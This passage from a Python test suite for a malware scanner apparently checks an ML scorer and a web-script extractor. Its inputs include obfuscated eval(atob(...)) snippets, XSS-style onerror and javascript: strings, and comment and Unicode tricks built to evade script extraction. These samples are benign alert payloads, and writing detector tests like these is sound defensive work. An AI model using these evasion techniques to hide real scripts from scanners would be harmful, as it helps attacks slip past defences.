    assert skip_b is None and vec_b is not None
    assert vec_a[32] == pytest.approx(1.0)
    assert vec_b[32] == pytest.approx(1.0)
    assert not np.allclose(vec_a[68:160], vec_b[68:160])


def test_bundled_script_ml_model_loads_with_pinned_sha256_and_scores_clean_js() -> None:
    """Spec 024: bundled rules/models/script_ml_v1.npz must verify SHA-256 and score clean JS."""
    clear_script_ml_cache()
    model = load_script_ml_model()
    assert len(model.tree_offsets) > 0
    assert model.feature_dim == SCRIPT_ML_FEATURE_DIM
    assert 0.0 < model.t_med <= model.t_high < 1.0

    clean_js = (
        b'"use strict";\n'
        b"function sum(arr) { return arr.reduce(function(a, b) { return a + b; }, 0); }\n"
        b"module.exports = { sum: sum };\n"
    )
    outcome = score_script_bytes(clean_js, file_type="js")
    assert outcome.status == "ok"
    assert outcome.band == "clean"
    assert outcome.probability is not None and outcome.probability < model.t_med


def test_feature_extractor_adversarial_html_unclosed_tags_and_comments_linear() -> None:
    """Strict O(N) HTML/SVG script extraction must not backtrack O(N^2) on broken tags.

    Tests BOTH sub-320 KiB payloads (ensuring the scanner loop actually executes
    all bytes) and >320 KiB Head+Tail windowed payloads.
    """
    payloads = (
        b"<!DOCTYPE html>" + b"<a " * 20_000,
        b"<!DOCTYPE html>" + b"<!-- --!>" * 30_000 + b"-->",
        b"<!DOCTYPE html>" + b"<!-- --!>" * 50_000 + b"-->",
        b"<!DOCTYPE html>" + b"<svg>" * 512 + b"</a>" * 70_000,
        b"<!DOCTYPE html>" + b"<svg>" * 1024 + b"</a>" * 200_000,
        b"</a " * 50_000,
        b'<a "' * 40_000,
        b'<a "' + b"<a " * 50_000,
        b"<div " + b"a " * 100_000 + b">",
        b"<!-- " + b"a>" * 100_000,
    )
    t0 = time.perf_counter()
    for payload in payloads:
        vec, skip = extract_script_ml_features(payload, file_type="html")
        assert skip is None
        assert vec is not None and vec.shape == (160,)
        assert bool(np.all(np.isfinite(vec)))
    elapsed = time.perf_counter() - t0
    assert elapsed < 5.0, f"Adversarial HTML feature extraction too slow: {elapsed:.2f}s"


def test_web_script_extractor_evasion_and_quote_fidelity() -> None:
    """Regression suite for HTML/SVG/HTA O(N) script extraction evasions."""
    from malaz.core.script_ml_features import SCRIPT_ML_WINDOW_BYTES, _extract_web_scripts

    # 1. >320 KiB HTML file must STILL extract & deobfuscate head+tail <script>
    big_html = (
        "<html><script>eval(atob('YWxlcnQoMSk='))</script><p>"
        + "A" * (SCRIPT_ML_WINDOW_BYTES + 4096)
        + "</p><script>document.write('tail')</script></html>"
    )
    ext_big, lim_big, to_big = _extract_web_scripts(big_html, deadline=None)
    assert not to_big and lim_big
    assert "atob('YWxlcnQoMSk=')" in ext_big
    vec_big, skip_big = extract_script_ml_features(big_html.encode("utf-8"), file_type="html")
    assert skip_big is None and vec_big is not None
    assert vec_big[32] == pytest.approx(1.0)  # deobf_changed
    assert vec_big[34] == pytest.approx(1.0)  # deobf_limit_hit (window truncated)

    # 2. HTML5 abrupt empty comments <!--> and <!---> must NOT swallow following <script>
    for prefix in ("<!-->", "<!--->"):
        ext_c, lim_c, to_c = _extract_web_scripts(
            f"{prefix}<script>eval(atob('YWxlcnQoMSk='))</script>", deadline=None
        )
        assert not to_c and not lim_c
        assert "atob('YWxlcnQoMSk=')" in ext_c

    # 3. Oversized >16 KiB SVG <path d="..."/> must NOT abort scanning subsequent <script>
    big_svg = (
        '<svg><path d="M0 0 ' + "L1 1 " * 4000 + '"/>'
        "<script><![CDATA[eval(atob('YWxlcnQoMSk='))]]></script></svg>"
    )
    ext_svg, lim_svg, to_svg = _extract_web_scripts(big_svg, deadline=None)
    assert not to_svg and not lim_svg
    assert ext_svg == "eval(atob('YWxlcnQoMSk='))"

    # 4. Invalid </scriptx inside <script> must NOT prematurely close the script body
    ext_sx, _, _ = _extract_web_scripts(
        "<script>var s = '</scriptx'; eval(atob('YWxlcnQoMSk='));</script>",
        deadline=None,
    )
    assert "eval(atob('YWxlcnQoMSk='))" in ext_sx

    # 5. Inline event handler >8,192 chars must NOT be silently dropped
    pad_9k = "A" * 9000
    long_onload = f'<body onload="var p=\'{pad_9k}\'; eval(atob(\'YWxlcnQoMSk=\'));">'
    ext_lo, lim_lo, _ = _extract_web_scripts(long_onload, deadline=None)
    assert not lim_lo and len(ext_lo) > 9000 and "atob('YWxlcnQoMSk=')" in ext_lo

    # 6. Quote-aware isolation: on*= text nested inside another quoted attribute is ignored
    nested = '<div id="c" data-bs-parent="<img src=1 onerror=alert(123)>" role="tab">'
    ext_n, lim_n, _ = _extract_web_scripts(nested, deadline=None)
    assert not lim_n and ext_n == ""


def test_unicode_expanding_lower_turkish_dotted_i_no_index_desync() -> None:
    """U+0130 ("\u0130".lower() -> 2 chars) must never desync HTML or API indices."""
    from malaz.core.script_ml_features import _count_api_clusters, _extract_web_scripts

    # 1. 1-char evasion <!--\u0130--> before <script> / <SCRIPT> must still extract
    html_comment = "<!--\u0130--><SCRIPT>eval(atob('YWxlcnQoMSk='))</SCRIPT>"
    ext_1, lim_1, to_1 = _extract_web_scripts(html_comment, deadline=None)
    assert not to_1 and not lim_1
    assert ext_1 == "eval(atob('YWxlcnQoMSk='))"
    vec_1, skip_1 = extract_script_ml_features(
        html_comment.encode("utf-8"), file_type="html"
    )
    assert skip_1 is None and vec_1 is not None
    assert vec_1[32] == pytest.approx(1.0)  # deobf_changed
    assert float(vec_1[44]) > 0.0  # Block 4 exec/eval cluster

    # 2. Turkish <title>\u0130stanbul</title> before <body onload=...> and HREF=javascript:
    html_tr = (
        "<title>\u0130stanbul</title>"
        "<body ONLOAD=\"eval(atob('YWxlcnQoMSk='))\">"
        "<a HREF=\"JAVASCRIPT:alert(1)\">link</a>"
    )
    ext_2, lim_2, to_2 = _extract_web_scripts(html_tr, deadline=None)
    assert not to_2 and not lim_2
    assert "eval(atob('YWxlcnQoMSk='))" in ext_2
    assert "JAVASCRIPT:alert(1)" in ext_2

    # 3. \u0130 inside first <script> must NOT corrupt </script> or swallow second <script>
    html_multi = '<script>var c="\u0130stanbul";</script><script>evil()</script>'
    ext_3, lim_3, to_3 = _extract_web_scripts(html_multi, deadline=None)
    assert not to_3 and not lim_3
    assert ext_3 == 'var c="\u0130stanbul";\nevil()'

    # 4. \u0130 before new Function(...) must NOT double-count Exec cluster (idx 0)
    counts_new, to_new = _count_api_clusters(
        'var c = "\u0130stanbul"; var f = new Function("return 1");', deadline=None
    )
    assert not to_new
    assert counts_new[0] == 1

    # 5. \u0130 before bare Function(...) must count 1, even when earlier "new" would align
    #    into the shifted low[...] slice under Unicode .lower() expansion
    counts_bare, to_bare = _count_api_clusters(
        'var c = "\u0130stanbul"; var f = Function("return 1");', deadline=None
    )
    assert not to_bare
    assert counts_bare[0] == 1

    evasive_bare = ("\u0130" * 10) + "new; var x = Function('evil')"
    counts_evasive, to_evasive = _count_api_clusters(evasive_bare, deadline=None)
    assert not to_evasive
    assert counts_evasive[0] == 1

    # 6. Unicode JS whitespace (NBSP U+00A0 / LS U+2028) between new and Function(
    #    is valid ECMAScript and must not fall through between ASCII \s and str.rstrip()
    for ws_ch in ("\u00a0", "\u2028"):
        counts_ws, to_ws = _count_api_clusters(
            f"var f = new{ws_ch}Function('return 1');", deadline=None
        )
        assert not to_ws
        assert counts_ws[0] == 1

    # 7. >5 ASCII spaces must not double-count, and non-word-boundary suffix must not suppress
    counts_wide, to_wide = _count_api_clusters(
        "var f = new          Function('return 1');", deadline=None
    )
    assert not to_wide
    assert counts_wide[0] == 1

    counts_nonwb, to_nonwb = _count_api_clusters(
        "aNew Function('return 1');", deadline=None
    )
    assert not to_nonwb
    assert counts_nonwb[0] == 1

    counts_nested, to_nested = _count_api_clusters(
        "Function(new Function('return 1'));", deadline=None
    )
    assert not to_nested
    assert counts_nested[0] == 2
